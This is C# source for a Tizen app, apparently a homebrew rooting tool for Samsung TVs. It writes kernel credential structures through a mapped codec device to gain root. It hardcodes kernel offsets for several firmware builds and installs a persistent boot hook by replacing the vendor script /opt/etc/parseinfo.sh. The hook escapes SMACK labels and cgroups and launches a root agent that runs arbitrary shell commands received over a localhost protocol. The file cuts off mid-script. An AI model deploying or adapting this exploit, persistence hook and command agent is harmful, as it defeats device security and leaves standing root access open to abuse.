// VetroPhysmapPersist 2.12.33 (v47) — ONE-SHOT root + persistent boot hook + root agent for Vetro (or restore)
// After the root patch it also serves the Vetro root-agent protocol (SAMSUNG-TV-ROOT/1) on 127.0.0.1:26202
// using the token written by the Vetro service; the boot hook starts this app at boot via app_launcher.
// Foreground dotnet UI app. On launch it runs the same physmap cred-patch one-shot as v10 (read+write
// only its own cred via ndp_codec mmap) and, now as uid 0, installs (or with -p:DefineConstants=RESTORE
// restores) the boot hook at /opt/etc/parseinfo.sh:
//  - AT-HUB.service (enabled at boot in starter.target.wants on the 1722 dump) runs
//    /opt/etc/parseinfo.sh as root (~10 s after boot);
//  - /opt is the RW data partition;
//  - kernel UEP exec check only targets ELF (SF_FILE_TYPE_MAX sits before SCRIPT/PE:
//    IS_SF_UEP_TARGET_TYPE is true only for ELF) and gawk has no UEP user check, so a
//    "#!/usr/bin/awk -f" script runs under the hook (same mechanism as Vetro's quick-wins hook);
//  - the installer uses the shared boot hook layout: /opt/etc/parseinfo.sh becomes a small AWK dispatcher
//    (ROOT-HOOK-DISPATCHER-v1) that repeats the vendor /proc/target_version write and starts every
//    /opt/etc/root-hooks.d/*.sh file in name order; Vetro's file is 41-vetro-persist.sh (marker
//    VETRO_PERSIST_ROOT_HOOK). The vendor script is kept once as /opt/etc/parseinfo.sh.vendor (mode 0644;
//    the older .physmap-orig name is read for migration). A single-file Vetro or TizenForge hook in parseinfo.sh
//    is moved to its own hook file first; existing hook files are never overwritten. The installer accepts the
//    known vendor script (known sha / small bash with /proc/target_version), the dispatcher or a tool hook;
//    it writes the hook file and the dispatcher with LF UTF-8 (no BOM) and verifies bytes + sha256;
//  - the awk hook file writes the boot proof marker with the kernel Uid/Gid of the hook process (uid 0) and
//    uptime to /tmp/vetro-persist-boot.txt and /opt/usr/media/vprobe/persist-boot.txt, starts the root agent,
//    then exit 0; the dispatcher does the vendor write. Restore removes only this hook file and restores the
//    vendor script only when no hook files remain.
// The app also shows the boot marker left by the hook after the last boot, so reopening the app
// after a reboot proves the hook ran as root. No UEP flip, no update lock, no reboot.
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using ElmSharp;
using Tizen.Applications;

namespace VetroPhysmapProbe
{
    internal static class Native
    {
        [DllImport("libc", SetLastError = true)] internal static extern int open(string path, int flags);
        [DllImport("libc")] internal static extern int close(int fd);
        [DllImport("libc", SetLastError = true)] internal static extern IntPtr mmap(IntPtr addr, UIntPtr length, int prot, int flags, int fd, IntPtr offset);
        [DllImport("libc", SetLastError = true, EntryPoint = "mmap64")] internal static extern IntPtr mmap64(IntPtr addr, UIntPtr length, int prot, int flags, int fd, long offset);
        [DllImport("libc")] internal static extern int munmap(IntPtr addr, UIntPtr length);
        [DllImport("libc")] internal static extern int getpid();
        [DllImport("libc")] internal static extern uint getuid();
        [DllImport("libc")] internal static extern uint getgid();
        [DllImport("libc")] internal static extern uint geteuid();
        [DllImport("libc")] internal static extern uint getegid();
        [DllImport("libc", SetLastError = true)] internal static extern int chmod(string path, uint mode);
        [DllImport("libc", SetLastError = true)] internal static extern int kill(int pid, int sig);
        [DllImport("libc")] internal static extern int msgctl(int msqid, int cmd, IntPtr buf);
        [DllImport("libc")] internal static extern int system(string cmd);
        [DllImport("libc", SetLastError = true)] internal static extern int ioctl(int fd, int request, IntPtr arg);
        [DllImport("libc", SetLastError = true)] internal static extern int read(int fd, byte[] buf, int count);
        internal static int Errno() { return Marshal.GetLastWin32Error(); }
    }


    internal static class Agent
    {
        internal const string CFG = "/opt/usr/home/owner/share/vetro-physmap-agent.json";
        private const string STATUS1 = "/tmp/vetro-root-agent.txt";
        private const string STATUS2 = "/opt/usr/media/vprobe/root-agent-status.txt";
        private const int MAX_OUT = 1024 * 1024;
        private static readonly UTF8Encoding Utf8 = new UTF8Encoding(false);
        private static volatile string Last = "starting";
        private static volatile bool HbStarted = false;

        private static void Stat(string s)
        {
            Last = s;
            string line = DateTime.Now.ToString("HH:mm:ss") + " " + s + "\n";
            try { File.WriteAllText(STATUS1, line); } catch { }
            try { File.WriteAllText(STATUS2, line); } catch { }
        }

        internal static void Start()
        {
            Thread t = new Thread(Loop);
            t.IsBackground = true;
            t.Start();
            if (!HbStarted)
            {
                HbStarted = true;
                Thread h = new Thread(Hb);
                h.IsBackground = true;
                h.Start();
            }
        }

        // Heartbeat every 3 s: after a failure, the status file shows the last moment the agent was alive.
        private static void Hb()
        {
            while (true)
            {
                Thread.Sleep(3000);
                string line = "hb " + DateTime.Now.ToString("HH:mm:ss") + " " + Last + "\n";
                try { File.WriteAllText(STATUS2, line); } catch { }
                try { File.WriteAllText(STATUS1, line); } catch { }
            }
        }

        private static void Loop()
        {
            Stat("waiting");
            while (true)
            {
                try
                {
                    string cfg = null;
                    try { cfg = File.ReadAllText(CFG); } catch { }
                    if (cfg == null) { Stat("waiting for " + CFG); Thread.Sleep(2000); continue; }
                    Match mp = Regex.Match(cfg, "\"port\"\\s*:\\s*(\\d+)");
                    Match ms = Regex.Match(cfg, "\"secret\"\\s*:\\s*\"([A-Za-z0-9+/=]+)\"");
                    if (!mp.Success || !ms.Success) { Stat("bad agent config"); Thread.Sleep(2000); continue; }
                    int port = int.Parse(mp.Groups[1].Value);
                    byte[] secret = Convert.FromBase64String(ms.Groups[1].Value);
                    using (TcpClient client = new TcpClient())
                    {
                        IAsyncResult ar = client.BeginConnect("127.0.0.1", port, null, null);
                        if (!ar.AsyncWaitHandle.WaitOne(3000)) { Stat("connect timeout 127.0.0.1:" + port); client.Close(); Thread.Sleep(2000); continue; }
                        client.EndConnect(ar);
                        client.NoDelay = true;
                        using (NetworkStream stream = client.GetStream())
                        {
                            string hello = ReadLine(stream);
                            if (hello == null) throw new IOException("no hello");
                            string[] hf = hello.Split('\t');
                            if (hf.Length != 2 || hf[0] != "SAMSUNG-TV-ROOT/1") throw new IOException("bad hello");
                            byte[] nonce = HexDecode(hf[1]);
                            if (nonce.Length != 32) throw new IOException("bad nonce");
                            string label = "";
                            try { File.WriteAllText("/proc/self/attr/current", "_", new UTF8Encoding(false)); } catch { }
                            try { label = File.ReadAllText("/proc/self/attr/current").TrimEnd('\0', '\n', '\r'); } catch { }
                            string auth = "AUTH\t" + Native.getpid() + "\t" + Native.getuid() + "\t" + Native.geteuid() + "\t" + Native.getgid() + "\t" + Native.getegid() + "\t" + ReadCapEff() + "\t" + Convert.ToBase64String(Utf8.GetBytes(label));
                            WriteFrame(stream, nonce, secret, auth);
                            Stat("connected pid=" + Native.getpid() + " uid=" + Native.getuid() + " gid=" + Native.getgid() + " port=" + port);
                            long prev = 0;
                            while (true)
                            {
                                string line = ReadLine(stream);
                                if (line == null) break;
                                string payload = VerifyFrame(line, nonce, secret);
                                string[] f = payload.Split('\t');
                                if (f.Length < 2) throw new IOException("bad frame");
                                long seq;
                                if (!long.TryParse(f[1], out seq) || seq <= prev) throw new IOException("bad seq");
                                prev = seq;
                                if (f[0] == "EXEC" && f.Length == 4)
                                {
                                    int timeout;
                                    if (!int.TryParse(f[2], out timeout) || timeout < 100 || timeout > 300000) throw new IOException("bad timeout");
                                    string cmd = Utf8.GetString(Convert.FromBase64String(f[3]));
                                    CommandResult res = Execute(cmd, timeout);
                                    WriteFrame(stream, nonce, secret, "RESULT\t" + f[1] + "\t" + res.ExitCode + "\t" + (res.TimedOut ? "1" : "0") + "\t" + Convert.ToBase64String(res.StdOut) + "\t" + Convert.ToBase64String(res.StdErr));
                                }
                                else if (f[0] == "PING" && f.Length == 2)
                                {
                                    WriteFrame(stream, nonce, secret, "PONG\t" + f[1] + "\t" + Native.getuid() + "\t" + Native.geteuid() + "\t" + Native.getgid() + "\t" + Native.getegid());
                                }
                                else throw new IOException("unsupported frame " + f[0]);
                            }
                        }
                    }
                    Stat("disconnected; reconnecting");
                    Thread.Sleep(2000);
                }
                catch (Exception e)
                {
                    Stat("retry: " + e.GetType().Name + ": " + e.Message);
                    Thread.Sleep(2000);
                }
            }
        }

        private static string ReadCapEff()
        {
            try
            {
                foreach (string l in File.ReadAllLines("/proc/self/status"))
                    if (l.StartsWith("CapEff:")) return l.Substring(7).Trim();
            }
            catch { }
            return "0";
        }

        private static string ReadLine(Stream st)
        {
            List<byte> b = new List<byte>();
            while (true)
            {
                int c = st.ReadByte();
                if (c < 0) return b.Count == 0 ? null : Utf8.GetString(b.ToArray());
                if (c == 10) return Utf8.GetString(b.ToArray());
                if (c != 13) b.Add((byte)c);
                if (b.Count > 8 * 1024 * 1024) throw new IOException("line too large");
            }
        }

        private static string HexEncode(byte[] d)
        {
            var sb = new StringBuilder(d.Length * 2);
            for (int i = 0; i < d.Length; i++) sb.Append(d[i].ToString("x2"));
            return sb.ToString();
        }

        private static byte[] HexDecode(string h)
        {
            if (h == null || (h.Length & 1) != 0) throw new IOException("bad hex");
            byte[] r = new byte[h.Length / 2];
            for (int i = 0; i < r.Length; i++) r[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
            return r;
        }

        private static void WriteFrame(NetworkStream stream, byte[] nonce, byte[] secret, string payload)
        {
            byte[] data = Utf8.GetBytes(payload);
            byte[] buf = new byte[nonce.Length + 1 + data.Length];
            Buffer.BlockCopy(nonce, 0, buf, 0, nonce.Length);
            buf[nonce.Length] = 0;
            Buffer.BlockCopy(data, 0, buf, nonce.Length + 1, data.Length);
            string mac;
            using (var h = new HMACSHA256(secret)) mac = HexEncode(h.ComputeHash(buf));
            byte[] outb = Utf8.GetBytes(payload + "\t" + mac + "\n");
            stream.Write(outb, 0, outb.Length);
            stream.Flush();
        }

        private static string VerifyFrame(string line, byte[] nonce, byte[] secret)
        {
            int sep = line.LastIndexOf('\t');
            if (sep < 0) throw new IOException("no authenticator");
            string payload = line.Substring(0, sep);
            string obs = line.Substring(sep + 1);
            if (obs.Length != 64) throw new IOException("bad authenticator");
            byte[] data = Utf8.GetBytes(payload);
            byte[] buf = new byte[nonce.Length + 1 + data.Length];
            Buffer.BlockCopy(nonce, 0, buf, 0, nonce.Length);
            buf[nonce.Length] = 0;
            Buffer.BlockCopy(data, 0, buf, nonce.Length + 1, data.Length);
            string exp;
            using (var h = new HMACSHA256(secret)) exp = HexEncode(h.ComputeHash(buf));
            if (!string.Equals(obs, exp, StringComparison.OrdinalIgnoreCase)) throw new IOException("auth failed");
            return payload;
        }

        private sealed class CommandResult { public int ExitCode; public bool TimedOut; public byte[] StdOut; public byte[] StdErr; }

        private static CommandResult Execute(string command, int timeout)
        {
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = "/usr/bin/setsid";
            psi.ArgumentList.Add("/bin/sh");
            psi.ArgumentList.Add("-c");
            psi.ArgumentList.Add(command);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.EnvironmentVariables["PATH"] = "/usr/bin:/bin:/usr/sbin:/sbin";
            psi.EnvironmentVariables["LD_LIBRARY_PATH"] = "/dev/shm:/usr/lib/systemd";
            psi.EnvironmentVariables["DBUS_SYSTEM_BUS_ADDRESS"] = "kernel:path=/sys/fs/kdbus/0-system/bus;unix:path=/run/dbus/system_bus_socket";
            psi.RedirectStandardInput = true;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            using (Process p = Process.Start(psi))
            {
                if (p == null) throw new IOException("failed to start /bin/sh");
                try { p.StandardInput.Close(); } catch { }
                MemoryStream om = new MemoryStream(), em = new MemoryStream();
                Thread ot = new Thread(delegate () { Pump(p.StandardOutput.BaseStream, om); });
                Thread et = new Thread(delegate () { Pump(p.StandardError.BaseStream, em); });
                ot.IsBackground = true; et.IsBackground = true;
                ot.Start(); et.Start();
                bool exited = p.WaitForExit(timeout);
                if (!exited)
                {
                    int kr = Native.kill(-p.Id, 9);
                    if (kr < 0) { try { p.Kill(); } catch { } }
                    p.WaitForExit();
                }
                ot.Join(10000); et.Join(10000);
                return new CommandResult { ExitCode = exited ? p.ExitCode : 124, TimedOut = !exited, StdOut = Snapshot(om), StdErr = Snapshot(em) };
            }
        }

        private static void Pump(Stream st, MemoryStream mem)
        {
            try
            {
                byte[] chunk = new byte[8192];
                while (true)
                {
                    int n = st.Read(chunk, 0, chunk.Length);
                    if (n <= 0) break;
                    lock (mem)
                    {
                        int rem = MAX_OUT - (int)mem.Length;
                        if (rem > 0) mem.Write(chunk, 0, Math.Min(n, rem));
                    }
                }
            }
            catch { }
        }

        private static byte[] Snapshot(MemoryStream mem)
        {
            lock (mem) { return mem.ToArray(); }
        }
    }

    internal static class K
    {
        internal const uint KIMG_VIRT = 0xC0008000u;
        internal sealed class Variant
        {
            public string Name; public uint S0, S1, S2, S3; public uint InitTask, InitCred, Uep; public bool Dynamic;
            public uint TasksOff = 0x234u, PidOff = 0x2e0u, Modprobe = 0u;
            public uint RealCredOff = 0x3e4u, CredOff = 0x3e8u, CommOff = 0x3f0u;
            public uint FlagVA = 0u, Va2PaVA = 0u;
            public Variant(string name, uint s0, uint s1, uint s2, uint s3, uint initTask, uint initCred, uint uep)
            { Name = name; S0 = s0; S1 = s1; S2 = s2; S3 = s3; InitTask = initTask; InitCred = initCred; Uep = uep; }
        }
        // 1722.0 = KantSU2E (KSU2EB Image); 1722.1 = PontusM (T-PTMUABC Image, sdp_codec drivers).
        // Same task/cred offsets (verified on both Images); init_task/init_cred differ; uep=0 means not read.
        internal static readonly Variant[] VARIANTS = {
            new Variant("KSU2E-1722.0", 0xeb004406u, 0xe10f9000u, 0xe229901au, 0xe319001fu, 0xC0867200u, 0xC086CB20u, 0xC0887244u),
            new Variant("PTMU-1722.1", 0xeb00441eu, 0xe10f9000u, 0xe229901au, 0xe319001fu, 0xC08A10C0u, 0xC08A6B80u, 0xC08C26C4u) { Modprobe = 0xC08A6F80u, FlagVA = 0xC089CEDCu, Va2PaVA = 0xC08BAFDCu },
            new Variant("NKLS-1722.1", 0xeb00461eu, 0xe10f9000u, 0xe229901au, 0xe319001fu, 0xC08AB300u, 0xC08B0DC0u, 0u) { Modprobe = 0xC08B11C0u, FlagVA = 0xC08A6EDCu, Va2PaVA = 0xC08C5224u },
            new Variant("PTML-1740.0", 0xeb0043feu, 0xe10f9000u, 0xe229901au, 0xe319001fu, 0xC08571C0u, 0xC085CB20u, 0xC0877344u),
            new Variant("NKLD-0090", 0xeb0044d6u, 0xe10f9000u, 0xe229901au, 0xe319001fu, 0xC094F180u, 0xC0954E04u, 0u) { TasksOff = 0x23Cu, PidOff = 0u, Modprobe = 0xC0955208u, RealCredOff = 0x3F4u, CredOff = 0x3F8u, CommOff = 0x400u, FlagVA = 0xC094AF1Cu, Va2PaVA = 0xC0969C94u },
        };
        internal const uint TASKS_OFF = 0x234u;
        internal const uint PID_OFF = 0x2e0u;
        internal const uint REAL_CRED_OFF = 0x3e4u;
        internal const uint CRED_OFF = 0x3e8u;
        internal const uint COMM_OFF = 0x3f0u;
        internal const uint CRED_UID_OFF = 4u;
        internal const int CRED_UID_LEN = 0x20;
        internal const uint CRED_CAPS_OFF = 0x30u;
        internal const int CAPS_LEN = 0x20;
        // Samsung sdp_sparsemem (PTMU-1722.1): runtime VA->PA table. All addresses are in the
        // first 512 MB direct-map region, so they are safely reachable with the kernel-image delta.
        internal const uint PAGE_OFFSET = 0xC0000000u;
        internal const uint SPARSEMEM_FLAG_VA = 0xC089CEDCu;
        internal const uint SPARSEMEM_VA2PA_VA = 0xC08BAFDCu;
        internal static uint[] Va2Pa = null;
        internal static string SparsememMode = "linear";
        internal static uint SparsememFlag = 0u;
        internal static uint ModprobeVA = 0xC08A6F80u;
        internal static void ResetSparsemem() { Va2Pa = null; SparsememMode = "linear"; SparsememFlag = 0u; ModprobeVA = 0xC08A6F80u; }
        internal static void InitSparsemem(PhysMem mem, uint delta, uint flagVA, uint tableVA)
        {
            Va2Pa = null; SparsememMode = "linear"; SparsememFlag = 0u;
            if (flagVA == 0u || tableVA == 0u) { SparsememMode = "linear-noargs"; return; }
            try
            {
                SparsememFlag = mem.Read32(flagVA - delta);
                if (SparsememFlag == 0u) { SparsememMode = "fallback(flag0)"; return; }
                // vmalloc_min and arm_lowmem_limit are __initdata and freed after boot, so
                // build_lowmem_conv_tbl filled 192 entries for the 4 MB chunks from
                // 0xC0000000 to 0xF0000000 (idx 0..191). Table has 256 entries (PA2VA at +0x400).
                int entries = 192;
                uint[] t = new uint[entries];
                uint tblPhys = tableVA - delta;
                int plausible = 0;
                for (int i = 0; i < entries; i++)
                {
                    t[i] = mem.Read32(tblPhys + (uint)(i * 4));
                    if (t[i] != 0u && (t[i] & 0x3FFFFFu) == 0u && t[i] < 0xF0000000u) plausible++;
                }
                if (plausible < 8) { Va2Pa = null; SparsememMode = "fallback(badtable:" + plausible + ")"; return; }
                Va2Pa = t;
                SparsememMode = "table";
            }
            catch { Va2Pa = null; SparsememMode = "linear-ex"; }
        }
        internal static bool InitSparsememAuto(PhysMem mem, uint basePhys, uint delta, uint initTaskVA, out string diag)
        {
            Va2Pa = null; SparsememMode = "linear"; SparsememFlag = 0u;
            diag = "auto=none";
            try
            {
                uint taskPhys = initTaskVA - delta;
                uint start = taskPhys + 0x16000u;
                int len = 0x8000;
                byte[] buf = mem.ReadBytes(start, len);
                uint firstBase = basePhys & 0xFFC00000u;
                for (int off = 0; off + 192 * 4 <= buf.Length; off += 4)
                {
                    uint v0 = BitConverter.ToUInt32(buf, off);
                    if (v0 != firstBase) continue;
                    int nz = 0, zeros = 0;
                    bool ok = true;
                    for (int i = 0; i < 192; i++)
                    {
                        uint v = BitConverter.ToUInt32(buf, off + i * 4);
                        if (v == 0u) { zeros++; continue; }
                        if ((v & 0x3FFFFFu) != 0u || v >= 0xF0000000u) { ok = false; break; }
                        nz++;
                    }
                    if (!ok || nz < 32) continue;
                    uint[] t = new uint[192];
                    for (int i = 0; i < 192; i++) t[i] = BitConverter.ToUInt32(buf, off + i * 4);
                    Va2Pa = t; SparsememMode = "table-auto"; SparsememFlag = 1u;
                    diag = "auto=table va=0x" + (start + (uint)off + delta).ToString("x8") + " nz=" + nz + " z=" + zeros;
                    return true;
                }
            }
            catch (Exception e) { diag = "auto=ERR " + e.GetType().Name; }
            return false;
        }
        internal static uint Phys(uint virt, uint delta)
        {
            if (Va2Pa != null && virt >= PAGE_OFFSET)
            {
                uint idx = (virt - PAGE_OFFSET) >> 22;
                if (idx < (uint)Va2Pa.Length)
                {
                    uint b = Va2Pa[idx];
                    if (b != 0u) return (virt & 0x3FFFFFu) | b;
                }
            }
            return virt - delta;
        }
        internal static bool IsLowmem(uint virt) { return virt >= 0xC0000000u && virt < 0xF0000000u; }
    }

    // How one physical page is exposed to us: the fixed address (0 = let the kernel choose), the flags,
    // the protection, and whether the node has to be reopened for every page. The strategy is discovered
    // once, in FindAlsa, and only after a node proves it can serve two DIFFERENT pages: on NKLS-1722.1
    // (UN50AU8000FXZA, T-NKLSAKUC-1722.1, 2026-12-21) comprC2D8 mapped the image page at 0x40008000 and
    // answered EINVAL for the next one, which aborted the whole walk.
    internal sealed class MapStrategy
    {
        internal readonly string Name;
        internal readonly string Path;
        internal readonly long Fixed;
        internal readonly int Prot;
        internal readonly int Flags;
        internal readonly bool Reopen;
        internal MapStrategy(string name, long fixedAddr, int prot, int flags, bool reopen, string path)
        {
            Name = name; Fixed = fixedAddr; Prot = prot; Flags = flags; Reopen = reopen; Path = path;
        }
    }

    internal sealed class PhysMem : IDisposable
    {
        private const int PROT_RW = 3, MAP_SHARED = 1, O_CLOEXEC_ = 0x80000;
        private readonly MapStrategy st;
        private int fd; private bool fdClosed;
        private uint curBase; private IntPtr curPtr;
        internal IntPtr LastMmapPtr = IntPtr.Zero;
        internal int LastMmapErrno = 0;
        internal string Mode { get { return st == null ? "?" : st.Name; } }
        internal PhysMem(int fd, MapStrategy strategy) { this.fd = fd; this.st = strategy; }
        internal PhysMem(int fd) : this(fd, new MapStrategy("anon-shared", 0, PROT_RW, MAP_SHARED, false, null)) { }
        private void Ensure(uint phys)
        {
            uint page = phys & 0xfffff000u;
            if (curPtr != IntPtr.Zero && curBase == page) return;
            if (curPtr != IntPtr.Zero) { Native.munmap(curPtr, (UIntPtr)0x1000); curPtr = IntPtr.Zero; }
            if (st.Reopen && st.Path != null)
            {
                if (fd >= 0) { try { Native.close(fd); } catch { } fd = -1; }
                fd = Native.open(st.Path, 0x800 | O_CLOEXEC_);
                if (fd < 0)
                {
                    LastMmapPtr = new IntPtr(-1); LastMmapErrno = Native.Errno();
                    throw new Exception("reopen " + st.Path + " errno=" + LastMmapErrno);
                }
            }
            IntPtr addr = st.Fixed == 0 ? IntPtr.Zero : new IntPtr(st.Fixed);
            IntPtr p = Native.mmap64(addr, (UIntPtr)0x1000, st.Prot, st.Flags, fd, (long)page);
            if (p == new IntPtr(-1) || p == IntPtr.Zero)
            {
                LastMmapPtr = new IntPtr(-1); LastMmapErrno = Native.Errno();
                throw new Exception("mmap(" + st.Name + " 0x" + page.ToString("x8") + ") errno=" + LastMmapErrno);
            }
            LastMmapPtr = p; LastMmapErrno = 0;
            curBase = page; curPtr = p;
        }
        internal uint Read32(uint phys)
        {
            Ensure(phys);
            return unchecked((uint)Marshal.ReadInt32(curPtr, (int)(phys & 0xfffu)));
        }
        internal byte[] ReadBytes(uint phys, int count)
        {
            byte[] dst = new byte[count];
            int done = 0;
            while (done < count)
            {
                uint p = phys + (uint)done;
                Ensure(p);
                int n = Math.Min(count - done, 0x1000 - (int)(p & 0xfffu));
                Marshal.Copy(new IntPtr(curPtr.ToInt64() + (p & 0xfffu)), dst, done, n);
                done += n;
            }
            return dst;
        }
        internal void WriteBytes(uint phys, byte[] src, int count)
        {
            int done = 0;
            while (done < count)
            {
                uint p = phys + (uint)done;
                Ensure(p);
                int n = Math.Min(count - done, 0x1000 - (int)(p & 0xfffu));
                Marshal.Copy(src, done, new IntPtr(curPtr.ToInt64() + (p & 0xfffu)), n);
                done += n;
            }
        }
        public void Dispose() { if (curPtr != IntPtr.Zero) { Native.munmap(curPtr, (UIntPtr)0x1000); curPtr = IntPtr.Zero; } if (!fdClosed && fd >= 0) { fdClosed = true; try { Native.close(fd); } catch { } } }
        internal void FlushMap() { if (curPtr != IntPtr.Zero) { Native.munmap(curPtr, (UIntPtr)0x1000); curPtr = IntPtr.Zero; curBase = 0; } }
    }

    internal static class Persist
    {
        internal const string HOOK = "/opt/etc/parseinfo.sh";
        internal const string HOOK_DIR = "/opt/etc/root-hooks.d";
        internal const string HOOK_FILE = HOOK_DIR + "/41-vetro-persist.sh";
        internal const string HOOK_UPDATE_FILE = HOOK_DIR + "/40-vetro.sh";
        internal const string HOOK_TF_FILE = HOOK_DIR + "/50-tizenforge.sh";
        internal const string BAK = "/opt/etc/parseinfo.sh.vendor";
        internal const string OLD_BAK = "/opt/etc/parseinfo.sh.physmap-orig";
        internal const string UPDATE_OLD_BAK = "/opt/etc/parseinfo.sh.vetro-orig";
        internal const string MARK = "VETRO_PERSIST_ROOT_HOOK";
        internal const string UPDATE_MARK = "VETRO_UPDATE_LOCK_HOOK";
        internal const string TF_MARK = "TIZENFORGE-ROOT-HOOK";
        internal const string DISPATCHER_MARK = "ROOT-HOOK-DISPATCHER-v1";
        internal const string BOOTMARK = "/tmp/vetro-persist-boot.txt";
        internal const string BOOTMARK2 = "/opt/usr/media/vprobe/persist-boot.txt";

        internal static string DispatcherScript()
        {
            var L = new List<string>();
            L.Add("#!/usr/bin/awk -f");
            L.Add("# " + DISPATCHER_MARK);
            L.Add("BEGIN {");
            L.Add("  repo = \"\"; model = \"\";");
            L.Add("  while ((getline l < \"/etc/prd_info.ini\") > 0) {");
            L.Add("    if (l ~ /^Build=/) { split(l, a, \"=\"); v = a[2]; sub(/;.*/, \"\", v); repo = v }");
            L.Add("    if (l ~ /^Model=/) { split(l, a, \"=\"); v = a[2]; sub(/;.*/, \"\", v); model = v }");
            L.Add("  }");
            L.Add("  close(\"/etc/prd_info.ini\");");
            L.Add("  if (repo != \"\" && model != \"\") {");
            L.Add("    printf \"__%s__%s\\n\", repo, model > \"/proc/target_version\";");
            L.Add("    close(\"/proc/target_version\");");
            L.Add("  }");
            L.Add("  system(\"H='" + HOOK_DIR + "'; L='/tmp/root-hooks.log'; for h in \\\"$H\\\"/*.sh; do [ -f \\\"$h\\\" ] || continue; IFS= read -r f < \\\"$h\\\"; case \\\"$f\\\" in *awk*) /usr/bin/awk -f \\\"$h\\\" >> \\\"$L\\\" 2>&1 & ;; *) /bin/sh < \\\"$h\\\" >> \\\"$L\\\" 2>&1 & ;; esac; done\");");
            L.Add("  exit 0");
            L.Add("}");
            L.Add("");
            return string.Join("\n", L.ToArray());
        }

        internal static string HookScript()
        {
            var L = new List<string>();
            L.Add("#!/usr/bin/awk -f");
            L.Add("# VETRO_PERSIST_ROOT_HOOK v2.12.33 org.vetro.physmap persistence boot hook");
            L.Add("BEGIN {");
            L.Add("  system(\"PATH=/usr/bin:/bin:/usr/sbin:/sbin; export PATH; exec /usr/bin/bash -c 'P=$PPID; ORIG=$(cat /proc/$P/attr/current); printf System > /proc/$P/attr/current 2>/dev/null; for p in /sys/fs/cgroup/systemd/cgroup.procs /sys/fs/cgroup/freezer/cgroup.procs /sys/fs/cgroup/cpu,cpuacct/cgroup.procs /sys/fs/cgroup/net_cls/cgroup.procs /sys/fs/cgroup/devices/cgroup.procs /sys/fs/cgroup/blkio/cgroup.procs /sys/fs/cgroup/cpuset/cgroup.procs /sys/fs/cgroup/unified/cgroup.procs /sys/fs/cgroup/systemd/tasks /sys/fs/cgroup/cpu,cpuacct/tasks; do echo $P > $p 2>/dev/null; done; if [ -n $ORIG ]; then echo -n $ORIG > /proc/$P/attr/current 2>/dev/null; fi'\");");
            L.Add("  system(\"PATH=/usr/bin:/bin:/usr/sbin:/sbin; export PATH; echo hook-awk-start $(date 2>/dev/null) uid=$(id -u 2>/dev/null) label=$(cat /proc/self/attr/current 2>/dev/null) cgroup=$(cat /proc/self/cgroup 2>/dev/null | tr '\\n' ',') >> /tmp/vetro-hook-ran 2>/dev/null\");");
            L.Add("  uid = \"?\"; gid = \"?\";");
            L.Add("  while ((getline l < \"/proc/self/status\") > 0) {");
            L.Add("    if (l ~ /^Uid:/) { sub(/^Uid:[ \\t]*/, \"\", l); uid = l }");
            L.Add("    if (l ~ /^Gid:/) { sub(/^Gid:[ \\t]*/, \"\", l); gid = l }");
            L.Add("  }");
            L.Add("  close(\"/proc/self/status\");");
            L.Add("  up = \"?\";");
            L.Add("  if ((getline l < \"/proc/uptime\") > 0) { split(l, a, \" \"); up = a[1] }");
            L.Add("  close(\"/proc/uptime\");");
            L.Add("  bid = \"?\";");
            L.Add("  if ((getline l < \"/proc/sys/kernel/random/boot_id\") > 0) { gsub(/[ \\t\\r\\n]/, \"\", l); bid = l }");
            L.Add("  close(\"/proc/sys/kernel/random/boot_id\");");
            L.Add("  mark = \"PERSIST_BOOT_OK uid=[\" uid \"] gid=[\" gid \"] uptime=\" up \" boot=\" bid \" hook=2.12.33\";");
            L.Add("  printf \"%s\\n\", mark > \"/tmp/vetro-persist-boot.txt\";");
            L.Add("  close(\"/tmp/vetro-persist-boot.txt\");");
            L.Add("  printf \"%s\\n\", mark > \"/opt/etc/persist-boot.txt\";");
            L.Add("  close(\"/opt/etc/persist-boot.txt\");");
            L.Add("  system(\"mkdir -p /opt/usr/media/vprobe 2>/dev/null; cp /tmp/vetro-persist-boot.txt /opt/usr/media/vprobe/persist-boot.txt 2>/dev/null; cp /tmp/vetro-persist-boot.txt /opt/usr/home/owner/content/Documents/vetro-persist-boot.txt 2>/dev/null\");");
            L.Add("  system(\"chmod 0644 /tmp/vetro-persist-boot.txt /opt/etc/persist-boot.txt /opt/usr/media/vprobe/persist-boot.txt /opt/usr/home/owner/content/Documents/vetro-persist-boot.txt 2>/dev/null; chsmack -a User::Pkg::org.vetro.physmap /tmp/vetro-persist-boot.txt /opt/etc/persist-boot.txt /opt/usr/media/vprobe/persist-boot.txt /opt/usr/home/owner/content/Documents/vetro-persist-boot.txt 2>/dev/null\");");
            foreach (string dl in AgentDaemonScript.Replace("\r\n", "\n").Split('\n'))
                L.Add("  print \"" + AwkStr(dl) + "\" > \"/tmp/vetro-agent-inline.sh\";");
            L.Add("  close(\"/tmp/vetro-agent-inline.sh\");");
            L.Add("  system(\"PATH=/usr/bin:/bin:/usr/sbin:/sbin; export PATH; echo hook-daemon > /tmp/vetro-agent-launch.log; chmod 0644 /tmp/vetro-agent-launch.log 2>/dev/null; chsmack -a User::Pkg::org.vetro.physmap /tmp/vetro-agent-launch.log 2>/dev/null; /usr/bin/setsid /usr/bin/bash -c 'P=$$; ORIG=$(cat /proc/self/attr/current); printf System > /proc/self/attr/current 2>/dev/null; for p in /sys/fs/cgroup/systemd/cgroup.procs /sys/fs/cgroup/freezer/cgroup.procs /sys/fs/cgroup/cpu,cpuacct/cgroup.procs /sys/fs/cgroup/net_cls/cgroup.procs /sys/fs/cgroup/devices/cgroup.procs /sys/fs/cgroup/blkio/cgroup.procs /sys/fs/cgroup/cpuset/cgroup.procs /sys/fs/cgroup/unified/cgroup.procs /sys/fs/cgroup/systemd/tasks /sys/fs/cgroup/cpu,cpuacct/tasks; do echo $$ > $p 2>/dev/null; done; if [ -n $ORIG ]; then echo -n $ORIG > /proc/self/attr/current 2>/dev/null; fi; exec /usr/bin/bash -s VETRO_AGENT_SMACK_HAT < /tmp/vetro-agent-inline.sh' >/tmp/vetro-hook-stdout.txt 2>/tmp/vetro-hook-stderr.txt & echo hook-spawn pid=$! > /tmp/vetro-hook-debug.txt; echo PATH=$PATH >> /tmp/vetro-hook-debug.txt; echo 